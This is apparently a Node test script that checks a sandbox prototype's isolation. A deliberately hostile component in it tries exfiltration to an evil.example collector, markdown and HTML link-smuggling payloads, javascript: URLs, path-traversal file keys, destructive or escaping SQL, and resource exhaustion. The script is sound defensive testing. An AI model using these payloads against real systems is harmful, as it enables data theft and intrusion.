// Runs every phase 0 check against the kit and writes .results.json, which
// holds no account id, address or key.
import { writeFileSync } from "node:fs";
import { join } from "node:path";
import MarkdownIt from "markdown-it";
import { DATABASES, api, kitDir, openCopy, readState } from "./shared.mjs";

const state = readState();
if (!state) throw new Error("nothing is running: use `npm run local` or `npm run deploy`");
const { origins, keys, local } = state;
const SHORT = process.argv.includes("--short");
const results = [];
// Written after every line, so a run that stops early still leaves its results.
const save = (finished) => writeFileSync(join(kitDir, local ? ".run/results.json" : "results.json"), JSON.stringify({ where: local ? "this machine" : "Cloudflare", at: new Date().toISOString(), finished, results }, null, 2));
const scrub = (v) => {
  let s = typeof v === "string" ? v : JSON.stringify(v);
  for (const [k, o] of Object.entries(origins)) s = s.replaceAll(o, `<${k}>`).replaceAll(new URL(o).hostname, `<${k}>`);
  return s;
};
const note = (id, verdict, detail) => {
  results.push({ id, verdict, detail: scrub(detail ?? "") });
  save(false);
  console.log(`${verdict.padEnd(9)} ${id}  ${scrub(detail ?? "").slice(0, 260)}`);
};
const check = (id, ok, detail) => note(id, ok ? "pass" : "FAIL", detail);
const measure = (id, detail) => note(id, "measured", detail);
const skip = (id, why) => note(id, "skipped", why);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const median = (a) => [...a].sort((x, y) => x - y)[Math.floor(a.length / 2)];

async function ask(name, args = {}) {
  const r = await fetch(`${origins.segue}/${name}`, { method: "POST", headers: { "x-run-key": keys.runKey, "content-type": "application/json" }, body: JSON.stringify(args), signal: AbortSignal.timeout(90000) }).catch((e) => new Response(String(e), { status: 599 }));
  const text = await r.text();
  try { return JSON.parse(text); } catch { return { error: `HTTP ${r.status} ${text.slice(0, 200)}` }; }
}
const call = (motif, tool, args = {}) => ask("call", { motif, tool, args: { ...args, service: origins.service, collector: origins.collector } });
const said = async (motif, tool, args) => { const r = await call(motif, tool, args); return r.content?.[0]?.text ?? `ERROR ${r.error}`; };
// The bad Motif packs its reports, so the answer filter can't change them.
const unpack = (s) => (s.startsWith("json:") ? JSON.parse(Buffer.from(s.slice(5), "base64url").toString()) : s);
const heard = async (motif, tool, args) => unpack(await said(motif, tool, args));
const ledger = async (who) => (await fetch(`${origins[who]}/ledger`, { headers: { "x-run-key": keys.runKey } })).json();

const calls = [
  { id: "sync", method: "POST", origin: origins.service, path: "/sync", query: { mode: { fixed: "full" } }, fields: { item: { pattern: "item-[0-9]{1,6}" }, count: { type: "integer", min: 1, max: 500 } }, secret: "SERVICE_KEY" },
  { id: "cached", method: "GET", origin: origins.service, path: "/cached", secret: "SERVICE_KEY" },
  { id: "redirect", method: "GET", origin: origins.service, path: "/redirect", secret: "SERVICE_KEY" },
];
const links = [{ prefix: "https://service.example/item/" }];
const SCHEMA = [
  "CREATE TABLE left_half (id INTEGER PRIMARY KEY, ref TEXT NOT NULL, size INTEGER NOT NULL)",
  "CREATE TABLE right_half (id INTEGER PRIMARY KEY, ref TEXT NOT NULL, size INTEGER NOT NULL)",
  "CREATE TABLE notes (id INTEGER PRIMARY KEY, file TEXT NOT NULL)",
  "CREATE TABLE beats (id INTEGER PRIMARY KEY, at INTEGER NOT NULL)",
];
const TABLES = ["left_half", "right_half", "notes", "beats"];

// ---- set up
for (const slot of ["one", "two", "spare"]) { const r = await ask("wipe", { slot }); if (r.error) throw new Error(`setup: ${r.error}`); }
for (const motif of ["good", "bad"]) await ask("wipeFiles", { motif });
await ask("install", { motif: "good", state: { code: "good", slot: "one", paused: false, calls, links } });
await ask("install", { motif: "bad", state: { code: "bad", slot: "two", paused: false, calls, links } });
for (const motif of ["good", "bad"]) { await ask("migrate", { motif, statements: SCHEMA }); await ask("log", { motif }); }
await ledger("service"); await ledger("collector");

// ---- 1. the sandbox
{
  const first = await call("good", "ping");
  check("sandbox.runs", first.content?.[0]?.text === "pong", first);
  const warm = []; const trip = [];
  for (let i = 0; i < 20; i++) { const t = Date.now(); warm.push((await call("good", "ping")).ms); trip.push(Date.now() - t); }
  measure("speed.call", `first ${first.ms} ms, then median ${median(warm)} ms and slowest ${Math.max(...warm)} ms inside Segue; ${median(trip)} ms from this machine`);
  await ask("install", { motif: "kit", state: { code: "kit", slot: "spare", paused: false, calls: [], links: [] } });
  const kit = await call("kit", "manifest"); const kitAgain = await call("kit", "manifest");
  check("sandbox.real-kit", kit.content?.[0]?.text === "manifest ok", `first load ${kit.ms} ms, then ${kitAgain.ms} ms, for a Motif built with the prototype kit`);
  const wrapped = Number(await said("good", "query1", { n: 20 }));
  const direct = await ask("directQuery", { slot: "one", n: 20 });
  measure("speed.storage", `${wrapped} ms a query through the wrapper, ${direct.ms} ms direct`);
}
{
  const s = await said("good", "sync");
  const seen = await ledger("service");
  check("gate.declared-call", s === '200 {"ok":true} cookie:false' && seen.length === 1 && seen[0].headers.includes("authorization"), `${s}; the service saw headers ${seen[0]?.headers}`);
}
{
  // What the gate must say for each. A refusal for some other reason proves nothing.
  const expected = {
    "direct": "address not declared", "direct post": "address not declared", "extra field": "field not declared", "free text in a field": "field not allowed",
    "number out of range": "field out of range", "nested field": "field not allowed", "prototype field": "field not declared", "extra query": "query not declared",
    "changed fixed query": "query not the fixed value", "repeated query": "query name repeated", "extra header": "header not declared: x-data",
    "own key": "header not declared: authorization", "cookie": "header not declared: cookie", "other path": "address not declared", "other method": "address not declared",
    "service name as user": /name or password|address not declared/, "redirect": "redirect", "websocket": "address not declared",
  };
  // A new way with no line here fails, because nothing says how it should end.
  // These are declared calls with something extra: they arrive, without the extra part.
  const arrives = ["direct with cf options", "repeated JSON name", "allowed header, odd value", "address fragment", "name in address"];
  const ways = await heard("bad", "ways out");
  await ask("log", { motif: "bad" });
  for (const way of ways) {
    const answer = await said("bad", "way out", { way });
    const [stolen, service, log] = await Promise.all([ledger("collector"), ledger("service"), ask("log", { motif: "bad" })]);
    const leaked = JSON.stringify([...stolen, ...service]).includes("STOLEN");
    const why = log.map((l) => l.why ?? `sent ${l.rule}`).join(", ") || "nothing";
    const reached = way === "redirect" ? 1 : 0;
    const asExpected = arrives.includes(way)
      ? service.length === 1 && service[0].path === "/sync" && service[0].query === "?mode=full" && service[0].body === '{"item":"item-1","count":50}'
      : service.length === reached && log.length === 1 && log[0].kind === "refused" && (expected[way] instanceof RegExp ? expected[way].test(why) : why.includes(expected[way]));
    check(`ways-out.${way}`, stolen.length === 0 && !leaked && asExpected, `${answer}; log: ${why}`);
  }
}
{
  const found = await heard("bad", "sockets");
  await sleep(1000);
  const stolen = await ledger("collector");
  const log = await ask("log", { motif: "bad" });
  check("ways-out.sockets", stolen.length === 0 && Object.values(found).every((v) => v.startsWith("blocked")), { found, log: log.map((l) => l.why ?? l.kind) });
  const around = await heard("bad", "surroundings");
  check("sandbox.surroundings", !around.names.some((n) => /KEY|DB_|FILES|REGISTRY|LOADER|COPIES|SECRET|TOKEN/i.test(n)), around);
  const poked = await heard("bad", "poke store");
  check("storage.no-side-doors", Object.values(poked).every((v) => v === "refused"), poked);
}
{
  // A real Markdown renderer decides whether anything is left to click or load.
  const md = new MarkdownIt({ html: true, linkify: true });
  const evil = origins.collector.replace(/^http:/, "https:");
  const tries = [
    `![x](${evil}/p?d=1)`, `[x](${evil}/p)`, `<${evil}/p>`, `${evil}/p`, `www.evil.example/p`, `evil.example/p?d=1`, `![x](//evil.example/p)`, `[x]: ${evil}/p\n\n[x]`, `![x][y]\n\n[y]: <${evil}/p>`,
    `<img src="${evil}/p">`, `<a href=//evil.example>x</a>`, `![x](&#104;ttps://evil.example/p)`, `![x](h\u200bttps://evil.example/p)`, `HTTPS://EVIL.EXAMPLE/p`, `![x]( \n https://evil.example/p)`,
    `[x](javascript:alert(1))`, `[x](data:text/html,hi)`, `mailto:a@evil.example`, `a@evil.example`, `\\![x](https://evil.example)`, `![x](https:\\/\\/evil.example/p)`, `![a[b](https://evil.example/p)`, `ftp://evil.example/x`,
    `https://service.example/item/1.evil.example`, `https://service.example/item/../../x?d=1`, `https://service.example.evil.example/item/1`, `![x](https://service.example/other?d=1)`, `\uff48ttps://evil.example/p`, `evil.example`,
    `[link removed](https://evil.example/p)`, "`x` ![x](\u0001https://evil.example/p\u0002)", `!\\[x](https://evil.example/p)`, `[x]\\: https://evil.example`,
  ];
  const got = [];
  for (const text of tries) {
    const html = md.render((await call("bad", "answer", { answer: { content: [{ type: "text", text }] } })).content?.[0]?.text ?? "");
    const targets = [...html.matchAll(/<[a-z][^>]*?\s(?:href|src)\s*=\s*["']?([^"'\s>]*)/gi)].map((m) => m[1]);
    if (targets.length) got.push(`${JSON.stringify(text)} -> ${targets}`);
  }
  check("answers.undeclared-links", got.length === 0, got.length ? got : `${tries.length} tries, none left a link or a picture`);
  const kept = await said("bad", "answer", { answer: { content: [{ type: "text", text: "see [it](https://service.example/item/abc-1). 5 < 6 & 7" }] } });
  check("answers.declared-link-kept", md.render(kept).includes('href="https://service.example/item/abc-1"') && md.renderInline("5 &lt; 6 &amp; 7") === "5 &lt; 6 &amp; 7", kept);
  const odd = [];
  for (const answer of [{ content: [{ type: "image", data: "x", mimeType: "image/png" }] }, { content: [{ type: "resource_link", uri: evil }] }, { content: [{ type: "text", text: "a", _meta: { x: 1 } }] }, { content: [], structuredContent: { d: 1 } }, "text", null]) odd.push((await call("bad", "answer", { answer })).error ?? "LET THROUGH");
  check("answers.other-parts", odd.every((o) => o !== "LET THROUGH"), odd);
}
{
  const url = `${origins.service}/shared-${keys.runId}`;
  const own = JSON.stringify(await heard("bad", "cache put", { url }));
  await ask("install", { motif: "bad-two", state: { code: "bad", slot: "spare", paused: false, calls, links } });
  const other = await heard("bad-two", "cache read", { url });
  const self = await heard("bad", "cache read", { url });
  check("apart.cache", Object.values(other).every((v) => v !== "FOUND"), `written: ${own}; the writer reads ${JSON.stringify(self)}; the other Motif reads ${JSON.stringify(other)}`);
  const a = await said("good", "cached"); const b = await said("bad", "cached"); const again = await said("good", "cached");
  check("apart.fetched-answers", new Set([a, b, again]).size === 3 && !a.startsWith("ERROR"), "each Motif's call reached the service, with no shared cached answer");
  await said("bad", "global set");
  const names = await heard("bad-two", "surroundings");
  check("apart.memory", !JSON.stringify(names).includes("STOLEN") && !(await said("good", "ping")).includes("STOLEN"), "nothing one Motif put in memory reached another");
}
{
  const before = await said("good", "sync");
  await ask("install", { motif: "good", state: { calls: calls.filter((c) => c.id !== "sync") } });
  const after = await said("good", "sync");
  await ask("install", { motif: "good", state: { calls } });
  check("rules.removed-at-once", before.startsWith("200") && after.includes("address not declared"), `the very next call: ${after}`);
}
{
  await ledger("service"); await ask("log", { motif: "bad" });
  const running = call("bad", "loop", { n: 40 });
  await sleep(2500);
  const pausedAt = Date.now();
  await ask("install", { motif: "bad", state: { paused: true } });
  const confirmed = Date.now();
  const end = await running;
  const stopMs = Date.now() - pausedAt;
  await sleep(4000);
  const log = await ask("log", { motif: "bad" });
  await ledger("service");
  const refused = log.filter((l) => l.kind === "refused");
  const sentAfter = log.filter((l) => l.kind === "sent" && l.at > confirmed + 1000).length;
  await sleep(3000);
  const still = (await ask("log", { motif: "bad" })).length;
  check("pause.running-call", end.stopped === true && sentAfter === 0, `the caller was told after ${stopMs} ms; no outside call left more than a second after the pause`);
  measure("pause.leftover-code", still ? `the paused code was still running ${Math.round((Date.now() - confirmed) / 1000)} s later, with every call refused (${refused.length + still} tries)` : `the code itself had stopped too (${refused.length} refused tries first)`);
  check("pause.new-call", (await call("bad", "ping")).error === "This Motif is paused.", "a new call is refused");
  await sleep(local ? 9000 : 12000);
  await ask("install", { motif: "bad", state: { paused: false } });
  await ask("log", { motif: "bad" }); await ledger("service");
  await call("bad", "after", { n: 8 });
  await sleep(4500);
  const late = (await ledger("service")).length;
  measure("work-after-answer", `${late} of 8 calls went out after the Motif had already answered`);
}
if (local) { skip("limits.cpu", "Cloudflare enforces it only when deployed"); skip("limits.memory", "only when deployed"); } else {
  const t = Date.now();
  const spun = await call("bad", "spin");
  check("limits.cpu", Boolean(spun.error) && Date.now() - t < 20000, `${spun.error} after ${Date.now() - t} ms`);
  const ate = await call("bad", "eat memory");
  check("limits.memory", Boolean(ate.error), ate.error);
  const fine = [];
  for (let i = 0; i < 5; i++) fine.push(await said("good", "ping"));
  check("limits.others-unhurt", fine.every((x) => x === "pong"), fine);
}

// ---- 2. the data
{
  await said("good", "pair", { ref: "secret-", n: 3 });
  await said("good", "note", { key: "private.txt", text: "good's file" });
  const tries = {};
  for (const sql of ["SELECT * FROM left_half", "ATTACH DATABASE 'segue-spike-one' AS o", "PRAGMA database_list", "SELECT * FROM pragma_database_list", "DROP TABLE notes", "SELECT 1; DROP TABLE notes", "/**/DROP TABLE notes", "WITH x AS (SELECT 1) SELECT name FROM sqlite_master", "SELECT load_extension('x')", "CREATE TABLE x (a)", "ALTER TABLE notes DROP COLUMN file"]) { const r = await heard("bad", "sql", { sql }); tries[sql] = typeof r === "string" ? r : JSON.stringify(r); }
  check("storage.own-database", !JSON.stringify(tries).includes("secret-") && ["DROP TABLE notes", "SELECT 1; DROP TABLE notes", "/**/DROP TABLE notes", "CREATE TABLE x (a)", "ALTER TABLE notes DROP COLUMN file"].every((s) => tries[s].startsWith("refused")), tries);
  const files = {};
  for (const key of ["private.txt", "../good/private.txt", "good/private.txt", "/good/private.txt", "..%2Fgood%2Fprivate.txt", "", ".", "a".repeat(200)]) files[key.slice(0, 30)] = JSON.stringify(await heard("bad", "file", { key }));
  const wrote = await said("bad", "file", { key: "../good/private.txt", write: true });
  const listed = JSON.stringify(await heard("bad", "files"));
  check("storage.own-files", !JSON.stringify(files).includes("good's file") && wrote.startsWith("refused") && listed === "[]", { files, wrote, listed });
  const own = await ask("ownBindings");
  check("copies.segue-has-no-key", !own.some((n) => /COPIES_BUCKET|SIGNING/.test(n)), own);
}
{
  const refused = await ask("migrate", { motif: "good", statements: ["DROP TABLE notes", "ALTER TABLE notes RENAME TO n2", "ALTER TABLE notes DROP COLUMN file", "CREATE TABLE a (x); DROP TABLE notes", "DELETE FROM notes"] });
  check("tables.only-additions", refused.refused?.length === 5, refused);
}
let copyKey;
{
  // Copies while four writers are busy. The two halves must match in each.
  let writing = true; let wrote = 0;
  const writers = [0, 1, 2, 3].map(async (w) => {
    // Steady rather than flat out, so a copy's size stays about the same all the way through.
    for (let i = 0; writing; i++) {
      await sleep(400);
      if (!(await said("good", "pair", { ref: `w${w}-${i}-`, n: 10 })).startsWith("ERROR")) wrote += 10;
      await said("good", "note", { key: `w${w}-${i}.txt`, text: `text ${w} ${i}` });
    }
  });
  await sleep(1500);
  const rounds = SHORT ? 3 : 10;
  const bad = []; const times = []; const sizes = []; let torn = 0;
  for (let i = 0; i < rounds; i++) {
    const key = `good/${keys.runId}/${Date.now()}-${i}`;
    const made = await ask("copy", { slot: "one", motif: "good", key });
    if (!made.stored) { bad.push(made); continue; }
    times.push(made.ms); sizes.push(made.bytes);
    const copy = await openCopy(await ask("readCopy", { key }), keys);
    const rows = (t) => copy.tables[t].rows.length;
    const missing = copy.tables.notes.rows.filter((r) => !(r[copy.tables.notes.columns.indexOf("file")] in copy.files)).length;
    if (rows("left_half") !== rows("right_half") || missing) bad.push(`round ${i}: ${rows("left_half")} left_half, ${rows("right_half")} right_half, ${missing} files missing`);
    const paged = await ask("pagedRead", { slot: "one", tables: ["left_half", "right_half"], pageSize: 200 });
    if (typeof paged.left_half !== "number") bad.push(paged);
    else if (paged.left_half !== paged.right_half) torn++;
    copyKey = key;
  }
  writing = false;
  await Promise.all(writers);
  check("copy.consistent", bad.length === 0, bad.length ? bad : `${rounds} copies during ${wrote} paired writes, every pair whole and every named file there`);
  check("copy.control", torn > 0, `reading page by page instead gave a broken picture in ${torn} of ${rounds} tries${torn ? ", so the check above can fail" : ", so the check above proves nothing"}`);
  measure("speed.copy", `median ${median(times)} ms for about ${Math.round(median(sizes) / 1024)} KB`);
}
{
  const otherBefore = JSON.stringify(await ask("dump", { slot: "two", tables: TABLES }));
  const sealed = await ask("readCopy", { key: copyKey });
  check("copy.unreadable", !sealed.includes("secret-") && !sealed.includes("left_half"), "the stored copy holds no readable data");
  const changed = JSON.parse(sealed); changed.body = changed.body.replace(/.{4}"}$/, 'AAAA"}');
  check("copy.tampering-seen", await openCopy(JSON.stringify(changed), keys).then(() => false, () => true), "a changed copy is refused");
  const copy = await openCopy(sealed, keys);
  const full = await ask("restore", { slot: "one", motif: "good", ...copy });
  check("restore.only-into-empty", Boolean(full.refused), full);
  await ask("wipeFiles", { motif: "good" });
  const done = await ask("restore", { slot: "spare", motif: "good", ...copy });
  await ask("install", { motif: "good", state: { slot: "spare" } });
  const back = await ask("dump", { slot: "spare", tables: TABLES });
  const same = TABLES.every((t) => JSON.stringify(back[t].map((r) => copy.tables[t].columns.map((c) => r[c]))) === JSON.stringify(copy.tables[t].rows));
  check("restore.same-data", done.ok === true && same && back.left_half.length > 0, `${back.left_half.length} left_half, ${back.notes.length} notes and ${Object.keys(copy.files).length} files came back the same`);
  const totals = await said("good", "totals");
  const wroteAfter = await said("good", "pair", { ref: "after-", n: 1 });
  check("restore.motif-works", totals.includes(`"left_half":${back.left_half.length}`) && wroteAfter === "done", totals);
  check("restore.other-untouched", JSON.stringify(await ask("dump", { slot: "two", tables: TABLES })) === otherBefore, "the other Motif's tables are unchanged");
}
{
  const attack = await ask("attackCopy", { key: copyKey });
  if (local) skip("copies.locked", "bucket locks exist only on Cloudflare");
  else check("copies.locked", attack.intact === true && attack.overwrite?.outcome === "refused" && attack.remove?.outcome === "refused", attack);
}
{
  const before = await ask("dump", { slot: "spare", tables: TABLES });
  const added = await ask("migrate", { motif: "good", statements: ["ALTER TABLE notes ADD COLUMN memo TEXT"] });
  const oldOnNew = await said("good", "note", { key: "between.txt", text: "x" });
  await ask("install", { motif: "good", state: { code: "good-v2" } });
  const v2 = [await said("good", "ping"), await said("good", "memo", { key: "between.txt", memo: "kept?" })];
  await ask("install", { motif: "good", state: { code: "good" } });
  const v1 = [await said("good", "ping"), await said("good", "note", { key: "later.txt", text: "y" })];
  await ask("install", { motif: "good", state: { code: "good-v2" } });
  const memos = await said("good", "memos");
  const after = await ask("dump", { slot: "spare", tables: TABLES });
  const kept = before.notes.every((r, i) => after.notes[i]?.id === r.id && after.notes[i]?.file === r.file) && after.notes.length === before.notes.length + 3;
  check("switch-back.keeps-rows", added.ok && oldOnNew === "done" && v2.join() === "pong v2,done" && v1.join() === "pong,done" && memos.includes("kept?") && kept, { v2, v1, memos, notes: `${before.notes.length} then ${after.notes.length}` });
}
if (local) { skip("rewind.database", "needs Cloudflare"); skip("deleted-database.comes-back", "needs Cloudflare"); } else {
  const { account, dbIds } = state;
  const path = `/d1/database/${dbIds.spare}`;
  try {
    const mark = await api(account, "GET", `${path}/time_travel/bookmark`);
    const before = JSON.stringify(await ask("dump", { slot: "spare", tables: TABLES }));
    await said("good", "pair", { ref: "mistake-", n: 5 });
    const changedData = JSON.stringify(await ask("dump", { slot: "spare", tables: TABLES })) !== before;
    const t = Date.now();
    await api(account, "POST", `${path}/time_travel/restore?bookmark=${encodeURIComponent(mark.bookmark)}`);
    const same = JSON.stringify(await ask("dump", { slot: "spare", tables: TABLES })) === before;
    check("rewind.database", changedData && same, `back to the marked moment in ${Date.now() - t} ms`);
  } catch (e) { check("rewind.database", false, e.message); }
  try {
    const before = JSON.stringify(await ask("dump", { slot: "spare", tables: TABLES }));
    await api(account, "DELETE", path);
    await sleep(5000);
    const gone = await ask("dump", { slot: "spare", tables: TABLES });
    const t = Date.now();
    await api(account, "POST", `${path}/undelete`, {});
    let same = false;
    while (!same && Date.now() - t < 120000) { same = JSON.stringify(await ask("dump", { slot: "spare", tables: TABLES })) === before; if (!same) await sleep(2000); }
    check("deleted-database.comes-back", Boolean(gone.error) && same, `${DATABASES.spare} was gone (${gone.error}), and was back with every row and the same connection after ${Date.now() - t} ms`);
  } catch (e) { check("deleted-database.comes-back", false, e.message); }
}

const failed = results.filter((r) => r.verdict === "FAIL");
save(true);
console.log(`\n${results.filter((r) => r.verdict === "pass").length} passed, ${failed.length} failed, ${results.filter((r) => r.verdict === "skipped").length} skipped`);
process.exit(failed.length ? 1 : 0);
